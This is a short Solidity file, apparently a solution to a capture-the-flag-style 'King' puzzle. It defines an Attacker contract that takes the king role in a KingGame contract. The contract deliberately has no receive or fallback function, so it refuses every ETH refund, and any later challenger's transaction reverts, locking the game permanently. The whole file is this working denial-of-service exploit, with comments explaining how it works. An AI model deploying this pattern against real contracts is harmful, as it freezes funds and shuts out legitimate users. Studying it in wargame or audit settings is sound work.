// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./King.sol";

contract Attacker {
    KingGame public victim;

    constructor(address _victim) {
        victim = KingGame(_victim);
    }

    // Become king once, then never accept ETH again
    function attack() external payable {
        victim.becomeKing{value: msg.value}();
    }

    // No receive() or fallback() - this rejects all ETH
    // So when someone tries to become king after us,
    // the victim contract tries to pay us, we reject it,
    // and their transaction reverts. We stay king forever.
}
